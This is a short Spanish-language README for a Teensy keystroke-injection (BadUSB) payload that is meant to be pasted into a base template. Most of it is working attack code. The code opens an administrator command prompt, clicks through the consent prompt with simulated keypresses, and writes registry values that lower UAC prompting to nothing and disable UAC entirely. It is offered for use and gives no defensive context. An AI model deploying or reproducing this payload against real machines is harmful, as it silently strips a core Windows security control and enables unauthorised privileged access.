##¿Que hace?
1. Cambia la configuración de control de cuentas de usuarios al nivel más bajo, permitiéndonos ejecutar aplicaciones como administrador sin confirmación.
1. Desactiva el UAC (Necesita reiniciarse)

##Créditos:
* Plantilla Base: [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)
* Payload(s): [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)

##Uso
1. Poner el código en la función payload al final de la [plantilla base](https://github.com/H3LL0WORLD/Teensy-Plantilla-Base).

```
// Delay promedio en milisegundos
int ds = 750;

// Abrir cmd como Admin
GUI(R);
delay(ds);
Escribir("powershell Start-Process cmd -Verb runAs");
delay(ds*2);
Izq();
Enter();
delay(ds*3);

// Modificar registro para cambiar la configuración de control de cuentas de usuarios al nivel mas bajo.
Escribir("reg add HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v ConsentPromptBehaviorAdmin /t REG_DWORD /d 0 /f");
Escribir("reg add HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v PromptOnSecureDesktop /t REG_DWORD /d 0 /f");

// Desactivar UAC (No surge efecto hasta despues de un reinicio)
Escribir("reg add HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 0 /f");

// Salir
Escribir("exit");
```
